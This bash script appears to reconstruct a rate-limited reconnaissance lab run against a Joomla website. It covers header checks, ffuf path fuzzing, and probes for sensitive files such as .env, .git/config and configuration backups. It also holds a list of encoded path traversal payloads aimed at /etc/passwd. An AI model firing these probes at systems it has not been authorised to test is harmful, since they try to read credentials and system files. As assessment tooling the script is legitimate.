#!/usr/bin/env bash
# Reconstructed commands for lab1_star (safe, read-only checks).
# Target: https://tk-riverhouse.ru/
# Policy: public GET/HEAD/OPTIONS only; no POST, no credential guessing,
#         no exploit attempts; ffuf -rate 3 -t 2; ~244 requests total.
# Do not re-run blindly: respect the target's rate limits and lab rules.
#
# CAVEAT: this is a readable reconstruction, not a byte-for-byte generator of
# raw/*.txt. During collection, wrappers/timestamps and fields such as rc=,
# shell_match=, curl_err=, plus some retry blocks, were added separately, so
# the output format may differ from the delivered raw logs.
# Also redact Set-Cookie values to "..." before saving any new raw log.
set -u

TARGET="https://tk-riverhouse.ru"
# Locally /tmp/opencode/bin/ffuf was used; override with FFUF_BIN=/path/to/ffuf.
FFUF="${FFUF_BIN:-ffuf}"
cd "$(dirname "$0")/.."

# 1. Headers, methods, robots, baseline 404
curl -sS --max-time 20 --max-filesize 1048576 -D - -o /dev/null "$TARGET/" | tee raw/01_headers_root.txt
curl -sS --max-time 20 --max-filesize 1048576 -D - -o /dev/null "$TARGET/robots.txt" | tee raw/01_headers_robots.txt
curl -sS --max-time 20 -X OPTIONS -D - -o /dev/null "$TARGET/" | tee raw/02_options_root.txt
curl -sS --max-time 20 -I "$TARGET/robots.txt" | tee raw/02_head_robots.txt
curl -sS --max-time 20 --max-filesize 1048576 "$TARGET/robots.txt" | tee raw/03_robots_body.txt
curl -sS --max-time 20 -D - -o /dev/null "$TARGET/definitely-not-existing-9f3a7c" | tee raw/04_baseline_404_headers.txt
curl -sS --max-time 20 "$TARGET/definitely-not-existing-9f3a7c" | head -c 1200 | tee raw/04_baseline_404_body_head.txt

# 2. Hidden paths / files with ffuf (39 base words x 5 variants = 195 requests)
"$FFUF" -noninteractive \
  -w scripts/wordlist_paths.txt \
  -u "$TARGET/FUZZ" \
  -e .bak,.old,.zip,.txt \
  -t 2 -rate 3 -timeout 10 \
  -mc all -fc 404 \
  -of json -o raw/05_ffuf_paths.json \
  2>&1 | tee raw/05_ffuf_paths_console.txt
python3 scripts/summarize_ffuf.py | tee raw/05_ffuf_summary.txt

# 3. Confirmation of notable ffuf hits (no login attempts, no credentials)
curl -sS --max-time 15 -D - "$TARGET/administrator" | tee raw/06_administrator_401.txt
curl -sS --max-time 15 -D - -o /dev/null "$TARGET/login" | tee raw/07_login_303.txt
curl -sS --max-time 15 -D - -o /dev/null "$TARGET/api" | tee raw/08_api_https_to_http_redirect.txt
curl -sS --max-time 15 -D - -o /dev/null "$TARGET/api/" | tee -a raw/08_api_https_to_http_redirect.txt
curl -sS --max-time 15 -D - -o /dev/null "$TARGET/api/" | tee raw/08_api_slash_headers.txt

# 4. Sensitive / service files and backups (sequential GET, rate <=3 req/s)
for p in \
  '/.env' '/.git/HEAD' '/.git/config' \
  '/configuration.php.bak' '/configuration.php.old' '/configuration.php~' \
  '/backup.zip' '/backup.tar.gz' '/site.zip' '/www.zip' '/nginx.conf' \
  '/administrator/manifests/files/joomla.xml'; do
  body="/tmp/opencode/service_body_$$.tmp"
  code=$(curl -sS --max-time 15 --max-filesize 65536 -o "$body" \
    -w '%{http_code} %{size_download} %{content_type}' "$TARGET$p")
  printf '%-48s -> status_size_type=[%s]\n' "$p" "$code"
  if [ "${code%% *}" = "200" ]; then
    echo "    first_bytes: $(head -c 240 "$body" | tr '\n' ' ')"
  fi
  rm -f "$body"
  sleep 0.35
done | tee raw/09_service_files.txt
# Previously timed-out paths were retried once:
for p in '/configuration.php.old' '/configuration.php~' '/administrator/manifests/files/joomla.xml'; do
  curl -sS --max-time 25 --max-filesize 65536 -o /dev/null \
    -w "$p -> %{http_code} %{size_download} %{content_type}\n" "$TARGET$p"
  sleep 0.4
done | tee -a raw/09_service_files.txt

# 5. Public Joomla distribution files (README/htaccess/web.config/LICENSE)
curl -sS --max-time 12 -D - "$TARGET/README.txt" | head -c 5000 | tee raw/10_public_joomla_files.txt
curl -sS --max-time 25 -D - "$TARGET/htaccess.txt" | head -c 1400 | tee raw/14_public_files_retry.txt
curl -sS --max-time 25 -D - "$TARGET/web.config.txt" | head -c 1400 | tee -a raw/14_public_files_retry.txt

# 6. Plain HTTP checks (no redirect following)
curl -sS --max-time 10 -D - -o /dev/null "http://tk-riverhouse.ru/" | tee raw/11_http_plain_check.txt
curl -sS --max-time 12 -D - -o /dev/null "http://tk-riverhouse.ru/api/" 2>&1 | tee -a raw/13_retries_and_400.txt

# 7. Path traversal probes with --path-as-is; no bodies dumped, only signatures
for p in \
  '/../../../../etc/passwd' \
  '/%2e%2e/%2e%2e/%2e%2e/etc/passwd' \
  '/%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd' \
  '/%252e%252e%252f%252e%252e%252fetc%252fpasswd' \
  '/images/../../../../etc/passwd' \
  '/templates/riverhouse/../../../../../../etc/passwd' \
  '/templates/riverhouse/css/../../../../../../etc/passwd' \
  '/templates/riverhouse/css/%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd' \
  '/templates/riverhouse/css/..%252f..%252f..%252fetc%252fpasswd' \
  '/..%5c..%5c..%5cetc%5cpasswd' \
  '/static/..%2f..%2f..%2fetc%2fpasswd' \
  '/etc/passwd' \
  '/index.php/../../../../etc/passwd'; do
  body="/tmp/opencode/trav_body_$$.tmp"
  meta=$(curl -sS --path-as-is --max-time 12 --max-filesize 65536 \
    -o "$body" -w '%{http_code}|%{size_download}|%{content_type}' "$TARGET$p" 2>/dev/null)
  root_match=$(grep -c '^root:.*:0:0:' "$body" 2>/dev/null || true)
  sha=$(sha256sum "$body" 2>/dev/null | cut -c1-16)
  printf '%-74s -> status_size_type=[%s] sha256_16=%s root_match=%s\n' "$p" "$meta" "$sha" "$root_match"
  rm -f "$body"
  sleep 0.4
done | tee raw/12_path_traversal.txt

# 8. Capture the 400 traversal rejection page and retry /etc/passwd once
curl -sS --path-as-is --max-time 15 -D - "$TARGET/../../../../etc/passwd" | head -c 700 | tee -a raw/13_retries_and_400.txt

# 9. PNG screenshots rendered strictly from the real raw logs
python3 scripts/render_text_png.py --in raw/01_headers_root.txt --out screenshots/01_headers_root.png --title 'Проверка 1: HTTP-заголовки корня /' --width 120
python3 scripts/render_text_png.py --in raw/02_options_root.txt --out screenshots/02_options_root.png --title 'Проверка 1: метод OPTIONS /' --width 120
python3 scripts/render_text_png.py --in raw/04_baseline_404_headers.txt --out screenshots/02b_baseline_404.png --title 'Проверка 1: baseline 404 (несуществующий путь)' --width 120
python3 scripts/render_text_png.py --in raw/05_ffuf_summary.txt --out screenshots/03_ffuf_paths.png --title 'ffuf: скрытые пути и файлы (39 слов x 5 вариантов, rate 3)' --width 138
python3 scripts/render_text_png.py --in raw/09_service_files.txt --out screenshots/04_service_files.png --title 'Проверка 3: служебные файлы и резервные копии' --width 132
python3 scripts/render_text_png.py --in raw/10_public_joomla_files.txt --out screenshots/05_public_joomla_files.png --title 'Проверка 3: публичные файлы Joomla (README.txt и др.)' --width 132
python3 scripts/render_text_png.py --in raw/14_public_files_retry.txt --out screenshots/05b_public_htaccess_webconfig.png --title 'Проверка 3: htaccess.txt и web.config.txt (200, публичные шаблоны)' --width 132
python3 scripts/render_text_png.py --in raw/06_administrator_401.txt --out screenshots/06_administrator_401.png --title 'Проверка 2: /administrator (401 Basic Auth, без подбора)' --width 120
python3 scripts/render_text_png.py --in raw/07_login_303.txt --out screenshots/06b_login_303.png --title 'Проверка 2: /login (303 Location на себя)' --width 120
python3 scripts/render_text_png.py --in raw/08_api_https_to_http_redirect.txt --out screenshots/07_api_https_to_http.png --title 'Проверка 1: HTTPS /api -> HTTP /api/ (downgrade)' --width 120
python3 scripts/render_text_png.py --in raw/12_path_traversal.txt --out screenshots/08_path_traversal.png --title 'Проверка 4: path traversal (curl --path-as-is)' --width 144
python3 scripts/render_text_png.py --in raw/13_retries_and_400.txt --out screenshots/09_traversal_retry_400.png --title 'Проверка 4: повтор /etc/passwd, 400 Bad Request, HTTP /api/' --width 132
